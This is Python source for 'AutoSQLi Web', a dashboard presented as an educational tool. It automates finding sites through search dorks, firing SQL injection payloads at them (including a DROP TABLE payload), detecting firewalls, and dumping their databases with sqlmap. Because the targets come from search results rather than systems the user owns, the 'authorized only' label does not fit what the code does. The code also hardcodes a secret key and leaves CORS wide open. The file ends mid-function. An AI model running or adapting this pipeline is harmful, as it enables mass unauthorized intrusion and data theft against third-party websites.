#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
AutoSQLi Web - Automated SQL Injection Testing Framework
Educational Cybersecurity Research Tool for Authorized Testing Only
स्वचालित SQL इंजेक्शन परीक्षण फ्रेमवर्क - केवल अधिकृत परीक्षण के लिए
"""

import os
import sys
import re
import json
import pickle
import subprocess
import threading
import time
import argparse
import logging
from datetime import datetime
from pathlib import Path
from urllib.parse import urlparse, urljoin, parse_qs, urlencode
from typing import List, Dict, Set, Optional, Tuple
import hashlib

# Flask और SocketIO imports
from flask import Flask, render_template_string, request, jsonify, send_file
from flask_socketio import SocketIO, emit

# Web scraping और HTTP requests
try:
    import cloudscraper
except ImportError:
    import requests as cloudscraper

from bs4 import BeautifulSoup
import lxml

# Async operations
import asyncio
import aiohttp

# Utilities
from tqdm import tqdm
from fake_useragent import UserAgent
from colorama import Fore, Back, Style, init

# Initialize colorama
init(autoreset=True)

# ============================================================================
# CONFIGURATION और CONSTANTS
# ============================================================================

VERSION = "1.0.0"
BANNER = f"""
{Fore.CYAN}╔═══════════════════════════════════════════════════════════╗
║                                                           ║
║     █████╗ ██╗   ██╗████████╗ ██████╗ ███████╗ ██████╗  ║
║    ██╔══██╗██║   ██║╚══██╔══╝██╔═══██╗██╔════╝██╔═══██╗ ║
║    ███████║██║   ██║   ██║   ██║   ██║███████╗██║   ██║ ║
║    ██╔══██║██║   ██║   ██║   ██║   ██║╚════██║██║▄▄ ██║ ║
║    ██║  ██║╚██████╔╝   ██║   ╚██████╔╝███████║╚██████╔╝ ║
║    ╚═╝  ╚═╝ ╚═════╝    ╚═╝    ╚═════╝ ╚══════╝ ╚══▀▀═╝  ║
║                                                           ║
║              Automated SQLi Testing Framework             ║
║                    Version {VERSION}                         ║
║          Educational Cybersecurity Research Tool          ║
║                                                           ║
╚═══════════════════════════════════════════════════════════╝{Style.RESET_ALL}
"""

# SQLi payloads for testing
SQLI_PAYLOADS = [
    "'", "\"", "' OR '1'='1", "\" OR \"1\"=\"1", 
    "' OR '1'='1' --", "\" OR \"1\"=\"1\" --",
    "' OR '1'='1' /*", "admin' --", "admin' #",
    "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
    "1' AND '1'='1", "1' AND '1'='2",
    "' AND 1=1--", "' AND 1=2--",
    "1 OR 1=1", "1 OR 1=2",
    "' WAITFOR DELAY '0:0:5'--",
    "1; DROP TABLE users--",
    "' OR SLEEP(5)--",
    "1' ORDER BY 1--", "1' ORDER BY 2--", "1' ORDER BY 3--",
]

# Error-based SQLi detection patterns
ERROR_PATTERNS = [
    r"SQL syntax.*MySQL",
    r"Warning.*mysql_.*",
    r"MySQLSyntaxErrorException",
    r"valid MySQL result",
    r"PostgreSQL.*ERROR",
    r"Warning.*pg_.*",
    r"valid PostgreSQL result",
    r"Npgsql\.",
    r"Driver.*SQL.*Server",
    r"OLE DB.*SQL Server",
    r"SQLServer JDBC Driver",
    r"SqlException",
    r"Oracle error",
    r"Oracle.*Driver",
    r"Warning.*oci_.*",
    r"Warning.*ora_.*",
    r"Microsoft Access Driver",
    r"JET Database Engine",
    r"Access Database Engine",
    r"SQLite/JDBCDriver",
    r"SQLite.Exception",
    r"System.Data.SQLite.SQLiteException",
    r"Warning.*sqlite_.*",
    r"SQLSTATE",
    r"Syntax error.*query expression",
]

# Default dorks for testing
DEFAULT_DORKS = [
    "inurl:product.php?id=",
    "inurl:news.php?id=",
    "inurl:article.php?id=",
    "inurl:page.php?id=",
    "inurl:item.php?id=",
    "inurl:category.php?id=",
    "inurl:show.php?id=",
    "inurl:detail.php?id=",
]

# ============================================================================
# LOGGING SETUP
# ============================================================================

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('autosqli.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

# ============================================================================
# UTILITY FUNCTIONS
# ============================================================================

def get_random_user_agent():
    """Random User-Agent generate करें"""
    try:
        ua = UserAgent()
        return ua.random
    except:
        return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

def clean_url(url: str) -> str:
    """URL को clean और validate करें"""
    url = url.strip()
    if not url.startswith(('http://', 'https://')):
        url = 'http://' + url
    return url

def extract_domain(url: str) -> str:
    """URL से domain extract करें"""
    try:
        parsed = urlparse(url)
        return parsed.netloc
    except:
        return ""

def is_valid_url(url: str) -> bool:
    """URL valid है या नहीं check करें"""
    try:
        result = urlparse(url)
        return all([result.scheme, result.netloc])
    except:
        return False

def get_url_hash(url: str) -> str:
    """URL का unique hash generate करें"""
    return hashlib.md5(url.encode()).hexdigest()[:8]

def save_state(data: dict, filename: str = "autosqli_state.pkl"):
    """Progress को save करें (resume के लिए)"""
    try:
        with open(filename, 'wb') as f:
            pickle.dump(data, f)
        logger.info(f"State saved to {filename}")
    except Exception as e:
        logger.error(f"Failed to save state: {e}")

def load_state(filename: str = "autosqli_state.pkl") -> Optional[dict]:
    """Saved state को load करें"""
    try:
        if os.path.exists(filename):
            with open(filename, 'rb') as f:
                return pickle.load(f)
    except Exception as e:
        logger.error(f"Failed to load state: {e}")
    return None

# ============================================================================
# DORK PROCESSOR CLASS
# ============================================================================

class DorkProcessor:
    """Google dorks को process करने के लिए class"""
    
    def __init__(self, socketio=None):
        self.dorks = []
        self.socketio = socketio
        
    def load_dorks(self, filepath: str) -> int:
        """Dorks file से load करें"""
        try:
            with open(filepath, 'r', encoding='utf-8') as f:
                self.dorks = [line.strip() for line in f if line.strip() and not line.startswith('#')]
            logger.info(f"Loaded {len(self.dorks)} dorks from {filepath}")
            self.emit_progress(f"Loaded {len(self.dorks)} dorks")
            return len(self.dorks)
        except Exception as e:
            logger.error(f"Failed to load dorks: {e}")
            self.emit_progress(f"Error loading dorks: {e}", 'error')
            return 0
    
    def load_dorks_from_text(self, text: str) -> int:
        """Text से dorks load करें"""
        self.dorks = [line.strip() for line in text.split('\n') if line.strip() and not line.startswith('#')]
        logger.info(f"Loaded {len(self.dorks)} dorks from text")
        self.emit_progress(f"Loaded {len(self.dorks)} dorks")
        return len(self.dorks)
    
    def get_dorks(self) -> List[str]:
        """सभी dorks return करें"""
        return self.dorks
    
    def emit_progress(self, message: str, level: str = 'info'):
        """SocketIO के through progress emit करें"""
        if self.socketio:
            self.socketio.emit('progress', {'message': message, 'level': level})

# ============================================================================
# LINK SCRAPER CLASS
# ============================================================================

class LinkScraper:
    """Search engines से links scrape करने के लिए class"""
    
    def __init__(self, socketio=None):
        self.links = set()
        self.socketio = socketio
        self.session = cloudscraper.create_scraper()
        self.session.headers.update({'User-Agent': get_random_user_agent()})
        
    def search_google(self, dork: str, num_results: int = 100) -> Set[str]:
        """Google search करें (simulated - actual googler integration)"""
        results = set()
        try:
            # Google search simulation (real implementation would use googler)
            self.emit_progress(f"Searching Google: {dork}")
            
            # Simulated search - in real scenario, use googler or Google Custom Search API
            search_url = f"https://www.google.com/search?q={dork}&num={num_results}"
            
            # Note: Real implementation needs proper Google search integration
            # This is a placeholder for demonstration
            logger.info(f"Google search: {dork}")
            
        except Exception as e:
            logger.error(f"Google search error: {e}")
            self.emit_progress(f"Google search error: {e}", 'error')
        
        return results
    
    def search_duckduckgo(self, dork: str, num_results: int = 100) -> Set[str]:
        """DuckDuckGo search करें"""
        results = set()
        try:
            self.emit_progress(f"Searching DuckDuckGo: {dork}")
            
            # DuckDuckGo HTML search
            url = f"https://html.duckduckgo.com/html/?q={dork}"
            response = self.session.get(url, timeout=10)
            
            if response.status_code == 200:
                soup = BeautifulSoup(response.text, 'lxml')
                links = soup.find_all('a', class_='result__url')
                
                for link in links[:num_results]:
                    href = link.get('href')
                    if href and is_valid_url(href):
                        results.add(clean_url(href))
                        
            logger.info(f"DuckDuckGo found {len(results)} links for: {dork}")
            
        except Exception as e:
            logger.error(f"DuckDuckGo search error: {e}")
            self.emit_progress(f"DuckDuckGo search error: {e}", 'error')
        
        return results
    
    def scrape_links_from_page(self, url: str) -> Set[str]:
        """एक page से सभी links extract करें"""
        links = set()
        try:
            response = self.session.get(url, timeout=10)
            if response.status_code == 200:
                soup = BeautifulSoup(response.text, 'lxml')
                
                for link in soup.find_all('a', href=True):
                    href = link['href']
                    full_url = urljoin(url, href)
                    
                    # Only keep URLs with parameters
                    if '?' in full_url and '=' in full_url:
                        links.add(full_url)
                        
        except Exception as e:
            logger.debug(f"Failed to scrape {url}: {e}")
        
        return links
    
    def scrape_all_dorks(self, dorks: List[str], max_results: int = 100) -> Set[str]:
        """सभी dorks के लिए links scrape करें"""
        all_links = set()
        
        for i, dork in enumerate(dorks, 1):
            self.emit_progress(f"Processing dork {i}/{len(dorks)}: {dork}")
            
            # Search using DuckDuckGo (more accessible than Google)
            ddg_links = self.search_duckduckgo(dork, max_results)
            all_links.update(ddg_links)
            
            # Add delay to avoid rate limiting
            time.sleep(2)
            
            self.emit_progress(f"Found {len(all_links)} total links so far")
        
        self.links = all_links
        logger.info(f"Total unique links scraped: {len(all_links)}")
        return all_links
    
    def filter_vulnerable_patterns(self, links: Set[str]) -> Set[str]:
        """Potentially vulnerable URLs filter करें"""
        vulnerable = set()
        
        patterns = [
            r'\?id=\d+',
            r'\?page=\d+',
            r'\?cat=\d+',
            r'\?item=\d+',
            r'\?product=\d+',
            r'\?news=\d+',
            r'\?article=\d+',
        ]
        
        for link in links:
            for pattern in patterns:
                if re.search(pattern, link):
                    vulnerable.add(link)
                    break
        
        logger.info(f"Filtered {len(vulnerable)} potentially vulnerable URLs")
        return vulnerable
    
    def emit_progress(self, message: str, level: str = 'info'):
        """SocketIO के through progress emit करें"""
        if self.socketio:
            self.socketio.emit('progress', {'message': message, 'level': level})

# ============================================================================
# VULNERABILITY TESTER CLASS
# ============================================================================

class VulnTester:
    """SQL injection vulnerabilities test करने के लिए class"""
    
    def __init__(self, socketio=None):
        self.vulnerable_urls = []
        self.socketio = socketio
        self.session = cloudscraper.create_scraper()
        self.session.headers.update({'User-Agent': get_random_user_agent()})
        
    def test_url(self, url: str) -> Tuple[bool, str]:
        """Single URL को SQLi के लिए test करें"""
        try:
            # Original response
            original_response = self.session.get(url, timeout=10)
            original_content = original_response.text
            original_length = len(original_content)
            
            # Test with payloads
            for payload in SQLI_PAYLOADS[:5]:  # Test with first 5 payloads
                test_url = self.inject_payload(url, payload)
                
                try:
                    test_response = self.session.get(test_url, timeout=10)
                    test_content = test_response.text
                    
                    # Check for SQL errors
                    for pattern in ERROR_PATTERNS:
                        if re.search(pattern, test_content, re.IGNORECASE):
                            logger.info(f"SQLi vulnerability found: {url}")
                            return True, f"Error-based SQLi detected with payload: {payload}"
                    
                    # Check for significant content length difference
                    if abs(len(test_content) - original_length) > 100:
                        logger.info(f"Potential SQLi (content diff): {url}")
                        return True, f"Content-based SQLi detected with payload: {payload}"
                        
                except Exception as e:
                    logger.debug(f"Test request failed: {e}")
                    continue
            
            return False, "No vulnerability detected"
            
        except Exception as e:
            logger.error(f"Failed to test {url}: {e}")
            return False, f"Test failed: {e}"
    
    def inject_payload(self, url: str, payload: str) -> str:
        """URL में payload inject करें"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        # Inject payload into first parameter
        if params:
            first_param = list(params.keys())[0]
            params[first_param] = [str(params[first_param][0]) + payload]
            
            new_query = urlencode(params, doseq=True)
            return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
        
        return url
    
    def test_waf(self, url: str) -> Tuple[bool, str]:
        """WAF detection (simplified - real implementation would use WhatWaf)"""
        try:
            # Send suspicious request
            test_url = self.inject_payload(url, "' OR '1'='1")
            response = self.session.get(test_url, timeout=10)
            
            # Check for WAF signatures
            waf_signatures = [
                ('Cloudflare', ['cf-ray', 'cloudflare']),
                ('AWS WAF', ['x-amzn-requestid', 'x-amz-cf-id']),
                ('Akamai', ['akamai', 'x-akamai']),
                ('Sucuri', ['x-sucuri-id', 'sucuri']),
                ('ModSecurity', ['mod_security', 'modsecurity']),
            ]
            
            headers_str = str(response.headers).lower()
            content_str = response.text.lower()
            
            for waf_name, signatures in waf_signatures:
                for sig in signatures:
                    if sig in headers_str or sig in content_str:
                        return True, waf_name
            
            return False, "No WAF detected"
            
        except Exception as e:
            logger.debug(f"WAF detection failed: {e}")
            return False, "Unknown"
    
    def test_all_urls(self, urls: Set[str]) -> List[Dict]:
        """सभी URLs को test करें"""
        results = []
        total = len(urls)
        
        for i, url in enumerate(urls, 1):
            self.emit_progress(f"Testing {i}/{total}: {url}")
            
            is_vulnerable, details = self.test_url(url)
            has_waf, waf_name = self.test_waf(url)
            
            if is_vulnerable:
                result = {
                    'url': url,
                    'vulnerable': True,
                    'details': details,
                    'waf': waf_name if has_waf else 'None',
                    'timestamp': datetime.now().isoformat()
                }
                results.append(result)
                self.vulnerable_urls.append(result)
                
                # Emit vulnerable URL found
                self.emit_vuln(result)
                
                # Save to file
                self.save_vulnerable_url(result)
            
            # Rate limiting
            time.sleep(1)
        
        logger.info(f"Testing complete. Found {len(results)} vulnerable URLs")
        self.emit_progress(f"Testing complete. Found {len(results)} vulnerable URLs")
        return results
    
    def save_vulnerable_url(self, result: Dict):
        """Vulnerable URL को file में save करें"""
        try:
            with open('vuln_links.txt', 'a', encoding='utf-8') as f:
                f.write(f"{result['url']} | {result['details']} | WAF: {result['waf']}\n")
        except Exception as e:
            logger.error(f"Failed to save vulnerable URL: {e}")
    
    def emit_progress(self, message: str, level: str = 'info'):
        """SocketIO के through progress emit करें"""
        if self.socketio:
            self.socketio.emit('progress', {'message': message, 'level': level})
    
    def emit_vuln(self, vuln: Dict):
        """Vulnerable URL emit करें"""
        if self.socketio:
            self.socketio.emit('vulnerable', vuln)

# ============================================================================
# DUMPER CLASS (SQLMap Integration)
# ============================================================================

class Dumper:
    """SQLMap का use करके database dump करने के लिए class"""
    
    def __init__(self, socketio=None):
        self.dumps = []
        self.socketio = socketio
        self.dumps_dir = Path('dumps')
        self.dumps_dir.mkdir(exist_ok=True)
        
    def check_sqlmap(self) -> bool:
        """SQLMap installed है या नहीं check करें"""
        try:
            result = subprocess.run(['sqlmap', '--version'], 
                                  capture_output=True, 
                                  text=True, 
                                  timeout=5)
            return result.returncode == 0
        except:
            return False
    
    def dump_database(self, url: str) -> Tuple[bool, str]:
        """SQLMap का use करके database dump करें"""
        try:
            self.emit_progress(f"Starting dump for: {url}")
            
            # Create output directory
            url_hash = get_url_hash(url)
            output_dir = self.dumps_dir / url_hash
            output_dir.mkdir(exist_ok=True)
            
            # SQLMap command
            cmd = [
                'sqlmap',
                '-u', url,
                '--batch',
                '--random-agent',
                '--level=1',
                '--risk=1',
                '--threads=5',
                '--dbs',
                '--output-dir', str(output_dir)
            ]
            
            # Run SQLMap
            logger.info(f"Running SQLMap: {' '.join(cmd)}")
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
            
            # Read output
            output_lines = []
            for line in process.stdout:
                output_lines.append(line)
                logger.debug(line.strip())
            
            process.wait(timeout=300)  # 5 minutes timeout
            
            # Check if successful
            if process.returncode == 0:
                dump_info = {
                    'url': url,
                    'output_dir': str(output_dir),
                    'timestamp': datetime.now().isoformat(),
                    'status': 'success'
                }
                self.dumps.append(dump_info)
                self.emit_dump(dump_info)
                
                logger.info(f"Dump successful: {url}")
                return True, str(output_dir)
            else:
                logger.error(f"Dump failed: {url}")
                return False, "SQLMap execution failed"
                
        except subprocess.TimeoutExpired:
            logger.error(f"Dump timeout: {url}")
            return False, "Timeout"
        except Exception as e:
            logger.error(f"Dump error: {e}")
            return False, str(e)
    
    def dump_all(self, vulnerable_urls: List[Dict]) -> List[Dict]:
        """सभी vulnerable URLs को dump करें"""
        results = []
        total = len(vulnerable_urls)
        
        # Check if SQLMap is available
        if not self.check_sqlmap():
            self.emit_progress("SQLMap not found. Please install sqlmap.", 'error')
            logger.error("SQLMap not installed")
            return results
        
        for i, vuln in enumerate(vulnerable_urls, 1):
            url = vuln['url']
            self.emit_progress(f"Dumping {i}/{total}: {url}")
            
            success, output = self.dump_database(url)
            
            result = {
                'url': url,
                'success': success,
                'output': output,
                'timestamp': datetime.now().isoformat()
            }
            results.append(result)
            
            # Rate limiting
            time.sleep(5)
        
        logger.info(f"Dumping complete. {len([r for r in results if r['success']])} successful")
        return results
    
    def emit_progress(self, message: str, level: str = 'info'):
        """SocketIO के through progress emit करें"""
        if self.socketio:
            self.socketio.emit('progress', {'message': message, 'level': level})
    
    def emit_dump(self, dump: Dict):
        """Dump information emit करें"""
        if self.socketio:
            self.socketio.emit('dump', dump)

# ============================================================================
# WEB UI CLASS (Flask + SocketIO)
# ============================================================================

class WebUI:
    """Flask-based web interface"""
    
    def __init__(self, host='0.0.0.0', port=5000):
        self.app = Flask(__name__)
        self.app.config['SECRET_KEY'] = 'autosqli_secret_key_2026'
        self.socketio = SocketIO(self.app, cors_allowed_origins="*")
        
        self.host = host
        self.port = port
        
        # Initialize components
        self.dork_processor = DorkProcessor(self.socketio)
        self.link_scraper = LinkScraper(self.socketio)
        self.vuln_tester = VulnTester(self.socketio)
        self.dumper = Dumper(self.socketio)
        
        # State
        self.is_running = False
        self.current_task = None
        
        # Setup routes
        self.setup_routes()
        
    def setup_routes(self):
        """Flask routes setup करें"""
        
        @self.app.route('/')
        def index():
            """Main dashboard"""
            return render_template_string(HTML_TEMPLATE)
        
        @self.app.route('/upload_dorks', methods=['POST'])
        def upload_dorks():
            """Dorks file upload करें"""
            try:
                if 'file' in request.files:
                    file = request.files['file']
                    if file.filename:
                        filepath = f"uploaded_dorks_{int(time.time())}.txt"
                        file.save(filepath)
                        count = self.dork_processor.load_dorks(filepath)
                        return jsonify({'success': True, 'count': count})
                
                elif 'text' in request.form:
                    text = request.form['text']
                    count = self.dork_processor.load_dorks_from_text(text)
                    return jsonify({'success': True, 'count': count})
                
                return jsonify({'success': False, 'error': 'No dorks provided'})
                
            except Exception as e:
                logger.error(f"Upload error: {e}")
                return jsonify({'success': False, 'error': str(e)})
        
        @self.app.route('/start', methods=['POST'])
        def start_scan():
            """Automated scan start करें"""
            if self.is_running:
                return jsonify({'success': False, 'error': 'Scan already running'})
            
            try:
                # Start scan in background thread
                thread = threading.Thread(target=self.run_automated_scan)
                thread.daemon = True
                thread.start()
                
                return jsonify({'success': True, 'message': 'Scan started'})
                
            except Exception as e:
                logger.error(f"Start error: {e}")
                return jsonify({'success': False, 'error': str(e)})
        
        @self.app.route('/stop', methods=['POST'])
        def stop_scan():
            """Scan को stop करें"""
            self.is_running = False
            return jsonify({'success': True, 'message': 'Scan stopped'})
        
        @self.app.route('/status')
        def get_status():
            """Current status return करें"""
            return jsonify({
                'running': self.is_running,
                'task': self.current_task,
                'vulnerable_count': len(self.vuln_tester.vulnerable_urls),
                'dump_count': len(self.dumper.dumps)
            })
        
        @self.app.route('/dumps')
        def list_dumps():
            """सभी dumps की list return करें"""
            return jsonify(self.dumper.dumps)
        
        @self.app.route('/download/<path:filename>')
        def download_file(filename):
            """File download करें"""
            try:
                filepath = Path('dumps') / filename
                if filepath.exists():
                    return send_file(filepath, as_attachment=True)
                return jsonify({'error': 'File not found'}), 404
            except Exception as e:
                return jsonify({'error': str(e)}), 500
    
    def run_automated_scan(self):
        """Fully automated scan workflow"""
        try:
            self.is_running = True
            
            # Step 1: Load dorks
            self.current_task = "Loading dorks"
            dorks = self.dork_processor.get_dorks()
            
            if not dorks:
                # Use default dorks
                self.dork_processor.load_dorks_from_text('\n'.join(DEFAULT_DORKS))
                dorks = self.dork_processor.get_dorks()
            
            # Step 2: Scrape links
            self.current_task = "Scraping links"
            links = self.link_scraper.scrape_all_dorks(dorks, max_results=50)
            
            # Step 3: Filter vulnerable patterns
            self.current_task = "Filtering vulnerable URLs"
            vulnerable_patterns = self.link_scraper.filter_vulnerable_patterns(links)
            
            # Step 4: Test for vulnerabilities
            self.current_task = "Testing for SQL injection"
            vulnerable_urls = self.vuln_tester.test_all_urls(vulnerable_patterns)
            
            # Step 5: Dump databases
            if vulnerable_urls:
                self.current_task = "Dumping databases"
                self.dumper.dump_all(vulnerable_urls)
            
            # Complete
            self.current_task = "Completed"
            self.socketio.emit('progress', {
                'message': f'Scan complete! Found {len(vulnerable_urls)} vulnerable URLs',
                'level': 'success'
            })
            
            # Save state
            save_state({
                'vulnerable_urls': vulnerable_urls,
                'dumps': self.dumper.dumps,
                'timestamp': datetime.now().isoformat()
            })
            
        except Exception as e:
            logger.error(f"Scan error: {e}")
            self.socketio.emit('progress', {
                'message': f'Scan error: {e}',
                'level': 'error'
            })
        finally:
            self.is_running = False
            self.current_task = None
    
    def run(self):
        """Web server start करें"""
        print(BANNER)
        print(f"{Fore.GREEN}[+] Starting AutoSQLi Web Interface...")
        print(f"[+] Server running on http://{self.host}:{self.port}")
        print(f"[+] Open your browser and navigate to the URL above")
        print(f"{Style.RESET_ALL}")
        
        self.socketio.run(self.app, host=self.host, port=self.port, debug=False)

# ============================================================================
# HTML TEMPLATE (Embedded Dashboard)
# ============================================================================

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AutoSQLi - Automated SQL Injection Testing</title>
    <script src="https://cdn.socket.io/4.5.4/socket.io.min.js"></script>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: 'Courier New', monospace;
            background: linear-gradient(135deg, #0a0a0a 0%, #1a1a2e 100%);
            color: #00ff00;
            padding: 20px;
            min-height: 100vh;
        }
        
        .container {
            max-width: 1400px;
            margin: 0 auto;
        }
        
        .header {
            text-align: center;
            padding: 20px;
            background: rgba(0, 255, 0, 0.1);
            border: 2px solid #00ff00;
            border-radius: 10px;
            margin-bottom: 30px;
        }
        
        .header h1 {
            font-size: 2.5em;
            text-shadow: 0 0 10px #00ff00;
            margin-bottom: 10px;
        }
        
        .header p {
            color: #00cc00;
            font-size: 1.1em;
        }
        
        .grid {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 20px;
            margin-bottom: 20px;
        }
        
        .panel {
            background: rgba(0, 0, 0, 0.7);
            border: 2px solid #00ff00;
            border-radius: 10px;
            padding: 20px;
        }
        
        .panel h2 {
            color: #00ff00;
            margin-bottom: 15px;
            font-size: 1.5em;
            text-shadow: 0 0 5px #00ff00;
        }
        
        .upload-area {
            border: 2px dashed #00ff00;
            border-radius: 5px;
            padding: 30px;
            text-align: center;
            cursor: pointer;
            transition: all 0.3s;
        }
        
        .upload-area:hover {
            background: rgba(0, 255, 0, 0.1);
            border-color: #00ff00;
        }
        
        .btn {
            background: #00ff00;
            color: #000;
            border: none;
            padding: 12px 30px;
            font-size: 1.1em;
            font-weight: bold;
            border-radius: 5px;
            cursor: pointer;
            transition: all 0.3s;
            font-family: 'Courier New', monospace;
            margin: 5px;
        }
        
        .btn:hover {
            background: #00cc00;
            box-shadow: 0 0 20px #00ff00;
        }
        
        .btn:disabled {
            background: #666;
            cursor: not-allowed;
        }
        
        .btn-danger {
            background: #ff0000;
            color: #fff;
        }
        
        .btn-danger:hover {
            background: #cc0000;
            box-shadow: 0 0 20px #ff0000;
        }
        
        .log-area {
            background: #000;
            border: 1px solid #00ff00;
            border-radius: 5px;
            padding: 15px;
            height: 300px;
            overflow-y: auto;
            font-size: 0.9em;
            margin-top: 15px;
        }
        
        .log-entry {
            margin: 5px 0;
            padding: 5px;
            border-left: 3px solid #00ff00;
            padding-left: 10px;
        }
        
        .log-entry.error {
            border-left-color: #ff0000;
            color: #ff0000;
        }
        
        .log-entry.success {
            border-left-color: #00ff00;
            color: #00ff00;
        }
        
        .vuln-list {
            background: #000;
            border: 1px solid #00ff00;
            border-radius: 5px;
            padding: 15px;
            max-height: 400px;
            overflow-y: auto;
        }
        
        .vuln-item {
            background: rgba(0, 255, 0, 0.1);
            border: 1px solid #00ff00;
            border-radius: 5px;
            padding: 10px;
            margin: 10px 0;
        }
        
        .vuln-url {
            color: #00ff00;
            font-weight: bold;
            word-break: break-all;
        }
        
        .vuln-details {
            color: #00cc00;
            font-size: 0.9em;
            margin-top: 5px;
        }
        
        .stats {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 15px;
            margin-bottom: 20px;
        }
        
        .stat-box {
            background: rgba(0, 255, 0, 0.1);
            border: 2px solid #00ff00;
            border-radius: 10px;
            padding: 20px;
            text-align: center;
        }
        
        .stat-number {
            font-size: 3em;
            font-weight: bold;
            color: #00ff00;
            text-shadow: 0 0 10px #00ff00;
        }
        
        .stat-label {
            color: #00cc00;
            margin-top: 10px;
            font-size: 1.1em;
        }
        
        .textarea {
            width: 100%;
            background: #000;
            color: #00ff00;
            border: 1px solid #00ff00;
            border-radius: 5px;
            padding: 10px;
            font-family: 'Courier New', monospace;
            font-size: 0.9em;
            resize: vertical;
            min-height: 150px;
        }
        
        input[type="file"] {
            display: none;
        }
        
        .status-indicator {
            display: inline-block;
            width: 12px;
            height: 12px;
            border-radius: 50%;
            margin-right: 8px;
            animation: pulse 2s infinite;
        }
        
        .status-running {
            background: #00ff00;
        }
        
        .status-idle {
            background: #666;
        }
        
        @keyframes pulse {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.5; }
        }
        
        .full-width {
            grid-column: 1 / -1;
        }
        
        ::-webkit-scrollbar {
            width: 10px;
        }
        
        ::-webkit-scrollbar-track {
            background: #000;
        }
        
        ::-webkit-scrollbar-thumb {
            background: #00ff00;
            border-radius: 5px;
        }
        
        ::-webkit-scrollbar-thumb:hover {
            background: #00cc00;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🔒 AutoSQLi Web Interface</h1>
            <p>Automated SQL Injection Testing Framework | Educational Research Tool</p>
            <p style="color: #ff0000; margin-top: 10px;">⚠️ For Authorized Testing Only | स्वचालित SQL इंजेक्शन परीक्षण</p>
        </div>
        
        <div class="stats">
            <div class="stat-box">
                <div class="stat-number" id="dorkCount">0</div>
                <div class="stat-label">Dorks Loaded</div>
            </div>
            <div class="stat-box">
                <div class="stat-number" id="vulnCount">0</div>
                <div class="stat-label">Vulnerabilities Found</div>
            </div>
            <div class="stat-box">
                <div class="stat-number" id="dumpCount">0</div>
                <div class="stat-label">Databases Dumped</div>
            </div>
        </div>
        
        <div class="grid">
            <div class="panel">
                <h2>📁 Upload Dorks</h2>
                <div class="upload-area" onclick="document.getElementById('fileInput').click()">
                    <p>📤 Click to upload dorks.txt</p>
                    <p style="color: #00cc00; font-size: 0.9em; margin-top: 10px;">Or paste dorks below</p>
                </div>
                <input type="file" id="fileInput" accept=".txt">
                <textarea class="textarea" id="dorksText" placeholder="Paste dorks here (one per line)...
inurl:product.php?id=
inurl:news.php?id=
inurl:article.php?id="></textarea>
                <button class="btn" onclick="uploadDorks()">📤 Load Dorks</button>
            </div>
            
            <div class="panel">
                <h2>🎯 Control Panel</h2>
                <div style="margin: 20px 0;">
                    <p><span class="status-indicator" id="statusIndicator"></span>Status: <span id="statusText">Idle</span></p>
                    <p style="margin-top: 10px; color: #00cc00;">Task: <span id="currentTask">None</span></p>
                </div>
                <button class="btn" id="startBtn" onclick="startScan()">🚀 Start Automated Scan</button>
                <button class="btn btn-danger" id="stopBtn" onclick="stopScan()" disabled>⏹️ Stop Scan</button>
                <div style="margin-top: 20px;">
                    <h3 style="color: #00ff00; margin-bottom: 10px;">Workflow:</h3>
                    <ol style="color: #00cc00; line-height: 1.8;">
                        <li>Load dorks from file/text</li>
                        <li>Scrape links from search engines</li>
                        <li>Filter vulnerable patterns</li>
                        <li>Test for SQL injection</li>
                        <li>Dump databases with SQLMap</li>
                    </ol>
                </div>
            </div>
        </div>
        
        <div class="grid">
            <div class="panel">
                <h2>📊 Live Progress Log</h2>
                <div class="log-area" id="logArea"></div>
            </div>
            
            <div class="panel">
                <h2>🎯 Vulnerable URLs</h2>
                <div class="vuln-list" id="vulnList">
                    <p style="color: #666; text-align: center;">No vulnerabilities found yet...</p>
                </div>
            </div>
        </div>
        
        <div class="panel full-width">
            <h2>💾 Database Dumps</h2>
            <div id="dumpsList" style="color: #00cc00;">
                <p style="color: #666; text-align: center;">No dumps available yet...</p>
            </div>
        </div>
    </div>
    
    <script>
        const socket = io();
        let vulnCount = 0;
        let dumpCount = 0;
        let dorkCount = 0;
        
        // Socket.IO event handlers
        socket.on('connect', () => {
            addLog('Connected to server', 'success');
            updateStatus();
        });
        
        socket.on('progress', (data) => {
            addLog(data.message, data.level);
        });
        
        socket.on('vulnerable', (vuln) => {
            addVulnerableURL(vuln);
            vulnCount++;
            document.getElementById('vulnCount').textContent = vulnCount;
        });
        
        socket.on('dump', (dump) => {
            addDump(dump);
            dumpCount++;
            document.getElementById('dumpCount').textContent = dumpCount;
        });
        
        // Functions
        function addLog(message, level = 'info') {
            const logArea = document.getElementById('logArea');
            const entry = document.createElement('div');
            entry.className = `log-entry ${level}`;
            const timestamp = new Date().toLocaleTimeString();
            entry.textContent = `[${timestamp}] ${message}`;
            logArea.appendChild(entry);
            logArea.scrollTop = logArea.scrollHeight;
        }
        
        function addVulnerableURL(vuln) {
            const vulnList = document.getElementById('vulnList');
            
            // Remove placeholder
            if (vulnList.querySelector('p')) {
                vulnList.innerHTML = '';
            }
            
            const item = document.createElement('div');
            item.className = 'vuln-item';
            item.innerHTML = `
                <div class="vuln-url">🎯 ${vuln.url}</div>
                <div class="vuln-details">
                    📝 ${vuln.details}<br>
                    🛡️ WAF: ${vuln.waf}<br>
                    ⏰ ${new Date(vuln.timestamp).toLocaleString()}
                </div>
            `;
            vulnList.insertBefore(item, vulnList.firstChild);
        }
        
        function addDump(dump) {
            const dumpsList = document.getElementById('dumpsList');
            
